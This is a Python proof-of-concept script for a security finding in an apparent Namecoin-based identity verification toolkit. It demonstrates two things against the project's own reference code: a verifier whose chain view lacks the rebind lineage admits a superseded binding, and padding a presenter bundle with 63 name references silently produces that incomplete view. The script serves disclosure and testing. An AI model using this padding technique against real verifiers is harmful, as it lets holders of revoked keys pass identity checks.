#!/usr/bin/env python3
"""PoC (custody / 0x13): a ChainView that simply lacks the b2_reg lineage makes a matured,
Step-3-activated 0x13 VOLUNTARY_REBIND "inert", so the SUPERSEDED binding B_1 is admitted again
(fail-open split-brain between two Tier-1 verifiers looking at the same chain).

Part 1 drives the real reference verifier through the CI dispatcher (bss.execute_security_case)
starting from the passing vector d11-0x13-voluntary-rebind-mode-none-exact-maturity-step3-admit.
Part 2 runs the real reference cold-observer adapter (nc_rpc_adapter.self_test mocks, instrumented
in memory only) to show that the adapter silently omits b2_reg lineages once max_hint_names is
reached, while still reporting a healthy, consistent, untruncated ChainView.
"""
import argparse
import copy
import json
import sys

ap = argparse.ArgumentParser()
ap.add_argument("--repo", default=str(__import__("pathlib").Path(__file__).resolve().parents[2]))
a = ap.parse_args()
sys.path.insert(0, a.repo + "/tools")
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402
import build_security_suite as bss  # noqa: E402

cases = {c["id"]: c for c in json.load(open(a.repo + "/vectors/security-conformance.json"))["cases"]}
BASE_ID = "d11-0x13-voluntary-rebind-mode-none-exact-maturity-step3-admit"
base = cases[BASE_ID]
B1, B2 = "id/alice-v1", "id/alice-v2"

def run(label, case):
    res = bss.execute_security_case(case)
    print(f"  [{label}] -> {res}")
    return res

def effective_binding(case):
    inp = case["inputs"]
    v = sv.Tier1Verifier(
        pinned_network=inp["chain"]["network"],
        pinned_genesis=inp["chain"]["genesis"],
        trusted_origin_issuer_pins=inp["trusted_origin_issuer_pins"],
    )
    st, err = v.verify_origin_and_status(inp["origin_bundle"], sv.ChainView(inp["chain"]))
    if err:
        return err, None
    eb = st["effective_binding"]
    return None, {"name": eb["name"], "registration": eb["registration"], "owner_policy": eb["owner_policy"],
                  "rebind_events": st.get("voluntary_rebind_events")}

print("=== Part 1: reference verifier (origin_status runner) ===")
print("base vector:", BASE_ID, "expected", base["expected_verdict"], base["expected_refusal"])
ch = base["inputs"]["chain"]
u13 = [u for u in ch["names"][B1]["updates"] if u.get("opreturn_hex")][0]
dec13 = sl.decode_opreturn(bytes.fromhex(u13["opreturn_hex"]))
print(f"  on-chain 0x13 on {B1} at h={u13['confirmed_height']}: b2_reg={dec13['b2_reg_txid'][:16]}..:{dec13['b2_reg_vout']} delay={dec13['delay_blocks']}; tip={ch['tip_height']}")
print(f"  b2_reg FIRSTUPDATE tx present in chain.txs: {dec13['b2_reg_txid'] in ch['txs']}")

# (A) honest presenter, complete view
rA = run("A honest bundle, complete view", copy.deepcopy(base))

# (B) holder of B_1 keys presents origin bundle WITHOUT the B_2 JSON; complete view
cB = copy.deepcopy(base)
cB["inputs"]["origin_bundle"].pop("voluntary_rebind_bindings", None)
cB["inputs"].pop("expect_rebind_outcome", None)
cB["inputs"].pop("expect_active_name", None)
rB = run("B B_1-holder bundle, complete view", cB)
cB2 = copy.deepcopy(cB)
b1_id = sl.object_id(cB2["inputs"]["origin_bundle"]["name_binding"])
cB2["inputs"]["assert_binding_id"] = b1_id
rB2 = run("B' same + assert_binding_id=id(B_1)", cB2)

# (C) identical presenter bundle, but the verifier's ChainView lacks the b2_reg lineage
#     (exactly what nc_rpc_adapter emits once max_hint_names is reached; b2_reg's tx stays in txs)
cC = copy.deepcopy(cB)
cC["inputs"]["chain"]["names"].pop(B2)
cC["inputs"]["chain"].get("name_registrations", {}).pop(B2, None)
cC["inputs"]["expect_rebind_outcome"] = "rejected"
cC["inputs"]["expect_active_name"] = B1
print(f"  [C] view: names={list(cC['inputs']['chain']['names'])}, b2_reg tx still in txs={dec13['b2_reg_txid'] in cC['inputs']['chain']['txs']}")
rC = run("C B_1-holder bundle, view WITHOUT b2_reg lineage (expect rejected/B_1)", cC)
cC2 = copy.deepcopy(cC)
cC2["inputs"].pop("expect_rebind_outcome"); cC2["inputs"].pop("expect_active_name")
cC2["inputs"]["assert_binding_id"] = b1_id
rC2 = run("C' same + assert_binding_id=id(B_1)", cC2)
errC, ebC = effective_binding(cC2)
print("  [C] effective_binding returned to entrypoints:", json.dumps(ebC)[:400] if ebC else errC)

print("\n=== Part 2: reference cold-observer adapter silently drops b2_reg lineages at max_hint_names ===")
src = open(a.repo + "/tools/nc_rpc_adapter.py", encoding="utf-8").read()
anchor = '    cv_mh13_cap = obs_mh13.build_chain_view(extra_names=["id/reb-a"], max_hint_names=2)\n'
assert anchor in src, "adapter anchor line not found"
probe = anchor + '    _POC_CAPTURE["full"] = cv_mh13\n    _POC_CAPTURE["cap"] = cv_mh13_cap\n' + (
    # Attacker-triggered variant with the DEFAULT max_hint_names=64: the presenter pads its bundle with 63
    # references to other existing names (any dict with a "name" field is harvested as a lookup hint).
    '    _pad_names = [f"d/pad{_i:02d}" for _i in range(63)]\n'
    '    for _i, _pn in enumerate(_pad_names):\n'
    '        _ptx = hashlib.sha256(f"poc-pad-{_i}".encode()).hexdigest()\n'
    '        txs[_ptx] = {"txid": _ptx, "blockhash": b150, "confirmations": 55, "vin": [], "vout": [{"n": 0, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=_pn.encode(), rand=bytes([_i + 1]) * 20, value=v1_b).hex()}}]}\n'
    '        _POC_PAD[_pn] = _ptx\n'
    '    def _mock_pad(method, *args):\n'
    '        if method == "name_history" and args and args[0] in _POC_PAD:\n'
    '            return [{"txid": _POC_PAD[args[0]], "vout": 0, "height": 150}]\n'
    '        return _mock_multihop_13(method, *args)\n'
    '    _obs_pad = ColdNamecoinObserver(_mock_pad, [("peer-a", mock_compare_rpc)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)\n'
    '    _POC_CAPTURE["pad"] = _obs_pad.build_chain_view(wire_objects=[{"padding": [{"name": _pn} for _pn in _pad_names]}], extra_names=["id/reb-a"])\n'
)
mod_ns = {"__name__": "nc_rpc_adapter_poc", "__file__": a.repo + "/tools/nc_rpc_adapter.py", "_POC_CAPTURE": {}, "_POC_PAD": {}}
exec(compile(src.replace(anchor, probe), "nc_rpc_adapter_poc", "exec"), mod_ns)  # in-memory only; repo untouched
mod_ns["self_test"]()
full, cap = mod_ns["_POC_CAPTURE"]["full"], mod_ns["_POC_CAPTURE"]["cap"]
def summarize(tag, cv):
    trunc = {nm: [bool(l.get("history_truncated")) for l in ls] for nm, ls in cv["name_registrations"].items()}
    print(f"  [{tag}] names={sorted(cv['names'])} node_reachable={cv['node_reachable']} bracket_consistent={cv['observation_bracket']['consistent']} history_truncated={trunc}")
summarize("max_hint_names=64 (default)", full)
summarize("max_hint_names=2  (cap hit)", cap)
b2b3_frames = []
for u in cap["names"]["id/reb-b"]["updates"]:
    if u.get("opreturn_hex"):
        d = sl.decode_opreturn(bytes.fromhex(u["opreturn_hex"]))
        if d["action"] == "0x13":
            b2b3_frames.append(d)
print(f"  capped view still carries the B->C 0x13 frame on id/reb-b: {len(b2b3_frames) == 1}; its b2_reg lineage id/reb-c present: {'id/reb-c' in cap['names']}")
pad = mod_ns["_POC_CAPTURE"]["pad"]
pad_a13 = [u for u in pad["names"]["id/reb-a"]["updates"] if u.get("opreturn_hex")]
print(f"  [default max_hint_names=64, presenter bundle padded with 63 existing-name refs] #lineages={len(pad['name_registrations'])} "
      f"id/reb-b present={'id/reb-b' in pad['names']} id/reb-a carries 0x13 frame={len(pad_a13) == 1} node_reachable={pad['node_reachable']} "
      f"bracket_consistent={pad['observation_bracket']['consistent']} any_truncated={any(l.get('history_truncated') for ls in pad['name_registrations'].values() for l in ls)}")

ok = (
    rA == ("ADMIT_AUTONOMOUS", None)
    and rB[0] == "REFUSE"
    and rB2 == ("REFUSE", "ORIGIN_BINDING_INVALID")
    and rC == ("ADMIT_AUTONOMOUS", None)
    and rC2 == ("ADMIT_AUTONOMOUS", None)
    and ebC is not None and ebC["name"] == B1
    and "id/reb-c" in full["names"] and "id/reb-c" not in cap["names"]
    and cap["node_reachable"] is True and cap["observation_bracket"]["consistent"] is True
    and "id/reb-b" not in pad["names"] and len(pad_a13) == 1 and pad["node_reachable"] is True
    and pad["observation_bracket"]["consistent"] is True
)
if ok:
    print("RESULT: CONFIRMED same chain, same presenter bundle: complete-view verifier refuses superseded B_1 (ORIGIN_BINDING_INVALID) while a verifier whose ChainView lacks the b2_reg lineage treats the matured 0x13 as inert and ADMITs B_1; the reference adapter silently produces such a view (healthy, untruncated) when the presenter pads its bundle with 63 name references (default max_hint_names=64)")
else:
    print("RESULT: NOT CONFIRMED")
